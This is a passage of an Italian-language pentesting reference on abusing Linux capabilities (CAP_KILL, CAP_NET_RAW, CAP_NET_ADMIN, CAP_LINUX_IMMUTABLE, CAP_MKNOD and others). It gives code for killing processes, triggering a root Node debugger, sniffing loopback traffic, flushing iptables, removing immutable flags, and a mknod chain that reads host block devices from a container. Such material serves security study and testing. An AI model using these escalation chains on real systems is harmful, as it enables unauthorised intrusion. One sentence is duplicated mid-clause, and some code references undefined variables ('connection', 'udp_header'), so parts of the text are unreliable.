**Questa capability aggira i controlli delle autorizzazioni per l'invio di segnali ai processi nei casi definiti dal kernel**.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Supponiamo che il binario **`python`** disponga di questa capability. Se potessi **modificare anche la configurazione di un servizio o di un socket** (o qualsiasi file di configurazione relativo a un servizio), potresti inserirvi una backdoor, quindi terminare il processo associato a quel servizio e attendere che il nuovo file di configurazione venga eseguito con la backdoor.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Escalation dei privilegi con kill**

Se disponi della capability kill e c'è un **programma Node in esecuzione come root** (o come un altro utente), probabilmente potresti **inviargli** il **segnale SIGUSR1** e fare in modo che **apra il debugger di Node** , a cui potrai connetterti.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Questa capability consente di associarsi alle porte Internet inferiori a 1024.** Non concede direttamente privilegi più ampi per l'escalation.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Se **`python`** dispone di questa capability, potrà mettersi in ascolto su qualsiasi porta e persino connettersi da essa a qualsiasi altra porta (alcuni servizi richiedono connessioni provenienti da porte con privilegi specifici).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) consente ai processi di **creare socket RAW e PACKET**, permettendo loro di generare e inviare pacchetti di rete arbitrari. Ciò può comportare rischi per la sicurezza negli ambienti containerizzati, come lo spoofing dei pacchetti, l'iniezione di traffico e l'aggiramento dei controlli di accesso alla rete. Gli attori malevoli potrebbero sfruttare questa possibilità per interferire con l'instradamento dei container o compromettere la sicurezza della rete host, soprattutto in assenza di adeguate protezioni firewall. Inoltre, **CAP_NET_RAW** supporta operazioni come il ping tramite richieste ICMP RAW.<sup>[[14]](#references)</sup>

**Può consentire l'acquisizione di pacchetti tramite un'interfaccia socket adeguata.** Non concede direttamente privilegi più ampi per l'escalation.<sup>[[14]](#references)</sup>

Per verificare un possibile percorso di esposizione delle credenziali, conferma anche che l'account corrente possa eseguire uno strumento di acquisizione con capability effettive, che il traffico pertinente attraversi un'interfaccia visibile nel suo namespace di rete e che i dati di autenticazione vengano inviati in testo in chiaro. Per esempio, le credenziali HTTP Basic su HTTP non cifrato possono essere osservate sull'interfaccia loopback se lo strumento di acquisizione può accedervi. Per passare a un altro account, è inoltre necessario che le credenziali acquisite funzionino per un'altra identità; una capability associata a un file o una richiesta di accesso visibile, da sole, non dimostrano il riutilizzo della password.

Su un host wireless, uno strumento eseguibile di verifica WPS come `reaver` con `CAP_NET_RAW` effettiva, insieme a un AP e a un'interfaccia in modalità monitor visibile tramite `iw dev`, costituisce un altro indizio da verificare. **Non** è la prova di un'escalation utilizzabile: l'AP deve esporre l'autenticazione tramite PIN WPS senza un blocco effettivo, essere raggiungibile dall'interfaccia wireless e divulgare una PSK; i privilegi dell'host cambiano solo se tale PSK viene riutilizzata per un account. L'enumerazione passiva dovrebbe riportare le modalità e le funzionalità delle interfacce, senza trasmettere probe né provare PIN. Consulta [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) per la vulnerabilità dei PIN WPS e [la documentazione del progetto Reaver](https://github.com/shift/reaver-wps) per il comportamento dello strumento.

**Esempio con un binario**

Se il binario **`tcpdump`** dispone di questa capability, potrai usarlo per acquisire informazioni sulla rete.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Se l'**ambiente** concede questa capability, anche **`tcpdump`** può usarla per sniffare il traffico.<sup>[[14]](#references)</sup>

**Esempio con un binario 2**

L'esempio seguente è codice **`python2`** che può essere utile per intercettare il traffico dell'interfaccia «**lo**» (**localhost**). Il codice proviene dal laboratorio «_I fondamenti: CAP-NET_BIND + NET_RAW_» di [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) conferisce al titolare la facoltà di **modificare le configurazioni di rete**, incluse le impostazioni del firewall, le tabelle di routing, i permessi dei socket e le impostazioni delle interfacce di rete nel namespace di rete corrente. Può anche abilitare la modalità promiscua su un'interfaccia in quel namespace; ciò può esporre il traffico recapitato a tale interfaccia, ma non consente di per sé di sniffare interfacce arbitrarie in altri namespace di rete.<sup>[[14]](#references)</sup>

Queste operazioni interessano il **namespace di rete corrente** del processo. Il controllo dello stato di rete dell'host richiede `--network=host`, `hostNetwork: true` in Kubernetes oppure una primitiva separata per entrare nel namespace. `CAP_NET_RAW` da sola non equivale a una shell generica sull'host, ma ha preso parte a una via di fuga documentata e specifica per protocollo: una catena storica in GCE combinava root, il namespace di rete dell'host, una via di fuga specifica per protocollo: una catena storica in GCE combinava root, il namespace di rete dell'host, `CAP_NET_ADMIN`, `CAP_NET_RAW`, traffico in chiaro verso i metadati e una richiesta dell'agente guest soggetta a race condition per iniettare una chiave SSH. Consulta [GCP - Fuga dal container Docker tramite la rete](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) per i prerequisiti completi e le precisazioni sui metadati moderni via HTTPS.

**Esempio con un binario**

Supponiamo che il **binario Python** disponga di queste capability.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Questa capability consente di modificare i flag degli inode, ad esempio quelli di immutabilità e di sola aggiunta.** Non concede direttamente privilegi più ampi né un'escalation dei privilegi.<sup>[[14]](#references)</sup>

**Esempio con un binario**

Se trovi un file immutabile e Python dispone di questa capability, puoi **rimuovere l'attributo di immutabilità e rendere modificabile il file:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Le operazioni `FS_IOC_GETFLAGS` e `FS_IOC_SETFLAGS` leggono e aggiornano i flag dell'inode; `FS_IMMUTABLE_FL` è il flag di immutabilità rimosso da questo esempio.<sup>[[27]](#references)</sup>

> [!TIP]
> Nota che di solito questo attributo di immutabilità viene impostato e rimosso usando:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) consente l'esecuzione della chiamata di sistema `chroot(2)`, che può permettere di evadere da una jail `chroot(2)` configurata in modo debole tramite tecniche note.<sup>[[11]](#references)[[14]](#references)</sup>

Questa è una **capacità di evasione da una jail chroot, non un'evasione autonoma dal container all'host**. Non espone il filesystem dell'host né aggira le relative autorizzazioni. Se la root dell'host è già montata o raggiungibile tramite `/proc/<pid>/root`, `chroot()` si limita a impostare quell'albero esistente come root dei percorsi del processo. Separatamente, per modificare i namespace di mount con `setns(2)` sono necessari sia `CAP_SYS_CHROOT` sia `CAP_SYS_ADMIN` nel namespace utente del chiamante, oltre a `CAP_SYS_ADMIN` nel namespace utente proprietario del namespace di mount di destinazione.<sup>[[14]](#references)</sup>

- [Come evadere da varie soluzioni chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: strumento per evadere da chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) consente l'esecuzione della chiamata di sistema `reboot(2)` per riavviare il sistema, anche con comandi come `LINUX_REBOOT_CMD_RESTART2`; consente inoltre `kexec_load(2)` e, da Linux 3.17 in poi, `kexec_file_load(2)` per caricare rispettivamente nuovi kernel o kernel di crash firmati.<sup>[[14]](#references)</sup>

All'interno di un namespace PID privato, una richiesta `reboot()` supportata termina il processo init di quel namespace invece di riavviare l'host. L'impatto sul riavvio dell'host richiede quindi il namespace PID iniziale, normalmente tramite la condivisione dei PID dell'host. Un'acquisizione del controllo basata su kexec richiede inoltre un'immagine compatibile, una chiamata di sistema disponibile e criteri di lockdown e firma permissivi. Non attivare nessuna delle due operazioni su un host condiviso soltanto per verificare la capacità:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) è stata separata dalla più ampia **CAP_SYS_ADMIN** in Linux 2.6.37, concedendo nello specifico la possibilità di usare la chiamata `syslog(2)`. Questa capacità consente di visualizzare gli indirizzi del kernel tramite `/proc` e interfacce simili quando l'impostazione `kptr_restrict` è pari a 1; tale impostazione controlla l'esposizione degli indirizzi del kernel. Da Linux 2.6.39, il valore predefinito di `kptr_restrict` è 0, il che significa che gli indirizzi del kernel sono esposti; per motivi di sicurezza, tuttavia, molte distribuzioni impostano questo valore su 1 (nasconde gli indirizzi a tutti tranne che all'UID 0) o 2 (nasconde sempre gli indirizzi).<sup>[[14]](#references)</sup>

Inoltre, **CAP_SYSLOG** consente di accedere all'output di `dmesg` quando `dmesg_restrict` è impostato su 1. Nonostante queste modifiche, **CAP_SYS_ADMIN** mantiene la possibilità di eseguire operazioni `syslog` per ragioni storiche.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) estende le funzionalità della chiamata di sistema `mknod` oltre la creazione di file normali, FIFO (pipe con nome) o socket di dominio UNIX. Consente in particolare di creare file speciali, tra cui:<sup>[[14]](#references)</sup>

- **S_IFCHR**: file speciali a caratteri, ovvero dispositivi come i terminali.
- **S_IFBLK**: file speciali a blocchi, ovvero dispositivi come i dischi.

Questa capacità è utile per i processi che devono creare file di dispositivo, inclusi dispositivi a caratteri o a blocchi.<sup>[[14]](#references)</sup>

È inclusa nell'insieme di capacità predefinito documentato per Docker; verificare la configurazione effettiva del runtime anziché presumere che tutte le distribuzioni usino le stesse impostazioni predefinite ([elenco delle capacità predefinite di Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Per evadere da un container, `CAP_MKNOD` può creare un riferimento mancante a un dispositivo host reale, ma **non** crea il dispositivo sottostante e **non** aggira il cgroup dei dispositivi. La catena completa richiede:

1. `CAP_MKNOD` effettiva nel namespace utente iniziale, perché la creazione dei dispositivi non è isolata nei namespace.
2. Il tipo di blocco o carattere corretto e i numeri major/minor del dispositivo host reale.
3. L’autorizzazione del device cgroup per aprire quel dispositivo.
4. Un lettore compatibile con il filesystem, oppure `CAP_SYS_ADMIN` per montare un filesystem a blocchi.
5. Le autorizzazioni del filesystem e dell’LSM per creare e usare il nodo.

Per un dispositivo a blocchi di laboratorio della famiglia ext, i cui numeri major/minor reali sono `252:1`, una verifica in sola lettura è:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Sostituisci i numeri con quelli indicati da `/sys/class/block/<device>/dev`. Se la creazione del nodo riesce, ma l’apertura restituisce `Operation not permitted`, il device cgroup sta ancora bloccando l’accesso. Questo è il risultato normale in un container che dispone solo di `CAP_MKNOD`, concessa per impostazione predefinita da Docker, senza un’autorizzazione esplicita per il dispositivo.

Esiste anche una distinta tecnica di **escalation dei privilegi locale con due punti d’appoggio** , che non va confusa con l’accesso diretto al dispositivo del container. Un processo root in un container che condivide lo spazio dei nomi utente iniziale può creare un nodo di dispositivo a blocchi, mentre una shell non privilegiata sull’host, con un UID corrispondente, apre quel nodo tramite `/proc/<container-pid>/root`. L’apertura viene quindi valutata nel cgroup della shell host, perciò il diniego del device cgroup del container non protegge più il dispositivo.<sup>[[7]](#references)</sup>

All’interno del container, crea il nodo e mantieni in esecuzione un processo con l’UID del punto d’appoggio host esistente:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Dalla shell host esistente con quell’UID, individua il PID host del processo container in attesa e usa la sua root di procfs come percorso del dispositivo:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Questa catena richiede entrambi i punti d’appoggio, uno spazio dei nomi utente con mappatura delle identità o condiviso, il permesso di attraversare il percorso di destinazione `/proc/<pid>/root`, un dispositivo reale con i numeri major/minor corretti e un cgroup esterno che consenta l’apertura. `hidepid`, le regole di accesso ptrace, un LSM, l’incompatibilità del filesystem o la rimappatura dello spazio dei nomi utente possono interromperla. La tecnica storica è utile proprio perché spiega come `/proc/<pid>/root` possa aggirare la restrizione del device cgroup *del container* ; non afferma che `CAP_MKNOD` da sola permetta di evadere da un container normalmente isolato.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Nei kernel Linux attuali dotati di capability sui file, **`CAP_SETPCAP`** consente a un thread di aggiungere al proprio insieme inheritable capability appartenenti al suo bounding set, rimuovere capability dal proprio bounding set e modificare i propri securebits. Non consente a un processo di concedere arbitrariamente capability a un altro processo; questo comportamento si applica solo ai kernel precedenti alla versione 2.6.25, privi di supporto per le capability sui file.<sup>[[14]](#references)</sup>

La chiamata di sistema `capset()` può modificare gli insiemi effective, permitted e inheritable di un thread, ma il nuovo insieme permitted non può contenere capability al di fuori dell’insieme permitted esistente e gli aggiornamenti dell’insieme inheritable restano soggetti ai vincoli del kernel.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [AttackDefense (Pentester Academy) - Laboratori di escalation dei privilegi con le capability Linux](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Escalation dei privilegi su Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Concetti di base sui container Linux: capability](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Capability Linux 101](https://linux-audit.com/linux-capabilities-101/)
- [5] [Sfruttare le capability Linux](https://www.linuxjournal.com/article/5737)
- [6] [Capacità eccessive](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Abuso dell’accesso ai namespace di montaggio tramite /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Le capability di Linux: perché esistono e come funzionano](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Capire le capability in Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC per aggirare seccomp se ptrace è consentito](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Come evadere da varie soluzioni chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - exploit originale di evasione da Docker tramite CAP_DAC_READ_SEARCH di Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - pagina del manuale Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - pagina del manuale Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - pagina del manuale Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - pagina del manuale Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - pagina del manuale Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Esecuzione dei container - documentazione di Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - pagina del manuale Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - pagina del manuale Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - pagina del manuale Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [contenuto dall’ami](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - pagina del manuale Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - pagina del manuale Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - pagina del manuale Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
